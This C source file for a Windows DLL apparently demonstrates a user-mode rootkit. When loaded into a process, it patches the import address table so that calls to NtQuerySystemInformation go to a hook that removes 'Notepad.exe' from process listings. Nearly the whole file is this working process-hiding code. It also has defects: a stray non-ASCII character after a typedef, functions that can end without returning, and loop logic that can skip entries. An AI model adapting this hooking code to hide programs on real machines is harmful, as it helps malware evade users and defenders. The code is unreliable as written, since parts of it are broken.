#include "pch.h"
#include <winternl.h>
#include <Windows.h>
#include <stdlib.h>

#define EXPORT __declspec(dllexport)

typedef NTSTATUS(NTAPI *proc_Func)(
    SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength);ס;

proc_Func original_nt_query;
PIMAGE_DOS_HEADER dos_header;

IMAGE_OPTIONAL_HEADER get_optional_header() {
    OutputDebugString("get_optional_header function was lunched!");

    
    PIMAGE_NT_HEADERS nt_headers;
    IMAGE_OPTIONAL_HEADER optional_header;


    HMODULE base_image = GetModuleHandleA(NULL);

    dos_header = (PIMAGE_DOS_HEADER)base_image;

    nt_headers = (PIMAGE_NT_HEADERS)((BYTE*)dos_header + dos_header->e_lfanew);

    optional_header = nt_headers->OptionalHeader;


    return optional_header;
}

IMAGE_IMPORT_DESCRIPTOR get_import_descriptor(IMAGE_OPTIONAL_HEADER optional_header,char* dll_name) {
    OutputDebugString("get_import_descriptor was lunched!");

    IMAGE_DATA_DIRECTORY data_directory;
    PIMAGE_IMPORT_DESCRIPTOR import_descriptor;

    data_directory = optional_header.DataDirectory[1];

    import_descriptor = (PIMAGE_IMPORT_DESCRIPTOR)((BYTE*)dos_header + data_directory.VirtualAddress);

    while (import_descriptor->FirstThunk != 0 && import_descriptor->OriginalFirstThunk != 0) {
        char* name = (char*)((BYTE*)dos_header + import_descriptor->Name);
        OutputDebugString(name);
            if (strcmp(name, dll_name) == 0) {
                OutputDebugString("found matching dll name");
                return *import_descriptor;
        }
            import_descriptor++;
    }



}

PIMAGE_THUNK_DATA get_iat(IMAGE_IMPORT_DESCRIPTOR import_descriptor,char* func_name) {
    OutputDebugString("Get_iat function was lunched!");

    PIMAGE_THUNK_DATA original_thunk_data = (PIMAGE_THUNK_DATA)((BYTE*)dos_header + import_descriptor.OriginalFirstThunk);
    PIMAGE_THUNK_DATA first_thunk_data = (PIMAGE_THUNK_DATA)((BYTE*)dos_header + import_descriptor.FirstThunk);
    PIMAGE_IMPORT_BY_NAME import_by_name;

    while (*(DWORD*)original_thunk_data != 0 && *(DWORD*)first_thunk_data != 0) {
        import_by_name = (PIMAGE_IMPORT_BY_NAME)((BYTE*)dos_header + original_thunk_data->u1.AddressOfData);
        if (strcmp(import_by_name->Name, func_name) == 0) {
            OutputDebugString("Found function!");
            return first_thunk_data;
        }

        
        original_thunk_data++;
        first_thunk_data++;
    }


}

NTSTATUS NTAPI NtQuerySystemInformation(
    SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength) {

    if (SystemInformationClass == SystemProcessInformation && SystemInformation != NULL && SystemInformationLength != 0) {
        OutputDebugString("The hook function proces");
        SYSTEM_PROCESS_INFORMATION process;
        
        NTSTATUS code = original_nt_query(SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);
        OutputDebugString("after first ntQuery");

        if (code == 0) {
            

            wchar_t* target = L"Notepad.exe";
            PSYSTEM_PROCESS_INFORMATION original_malloc_start = (PSYSTEM_PROCESS_INFORMATION)SystemInformation;
            PSYSTEM_PROCESS_INFORMATION next_process = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)(original_malloc_start)+original_malloc_start->NextEntryOffset);
            while (next_process->NextEntryOffset != 0) {
                if (next_process->ImageName.Buffer != NULL && _wcsicmp(next_process->ImageName.Buffer, target) == 0) {
                    original_malloc_start->NextEntryOffset = original_malloc_start->NextEntryOffset + next_process->NextEntryOffset;
                }

                original_malloc_start = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)original_malloc_start + original_malloc_start->NextEntryOffset);
                next_process = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)next_process + next_process->NextEntryOffset);
            }
            

            OutputDebugString("hidden");
         
        }

        return code;
         
    }
    else {
        return original_nt_query(SystemInformationClass, SystemInformation, SystemInformationLength, ReturnLength);
    }


}


void put_hook(PIMAGE_THUNK_DATA iat_sec) {
    OutputDebugString("put_hook function lunched");

    DWORD protaction;
    DWORD junk;

    BOOL unprotect = VirtualProtect(iat_sec, 4096, PAGE_READWRITE, &protaction);
    if (unprotect != 0) {
        OutputDebugString("changing iat");
        original_nt_query = (proc_Func)iat_sec->u1.Function;
        iat_sec->u1.Function = (DWORD_PTR)NtQuerySystemInformation;

        BOOL protect = VirtualProtect(iat_sec, 4096, protaction, &junk);
    }
    else {
        OutputDebugString("Put hook error");
        char digit[10];
        DWORD a = GetLastError();
        _itoa(a, digit, 10);
        OutputDebugString(digit);
        

    }
    

}



BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH: {
        OutputDebugString("DLL lunched!");
        IMAGE_OPTIONAL_HEADER optional_header = get_optional_header();
        IMAGE_IMPORT_DESCRIPTOR import_descriptor = get_import_descriptor(optional_header, "ntdll.dll");
        PIMAGE_THUNK_DATA iat_sec_nt = get_iat(import_descriptor,"NtQuerySystemInformation");
        PIMAGE_THUNK_DATA iat_sec_ntx = get_iat(import_descriptor, "NtQuerySystemInformationEx");
        PIMAGE_THUNK_DATA iat_sec_zw = get_iat(import_descriptor, "ZwQuerySystemInformation");
        PIMAGE_THUNK_DATA iat_sec_zwx = get_iat(import_descriptor, "ZwQuerySystemInformationEx");
        put_hook(iat_sec_nt);
        //put_hook(iat_sec_ntx);
        //put_hook(iat_sec_zw);
        //put_hook(iat_sec_zwx);



    }
        
 
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}

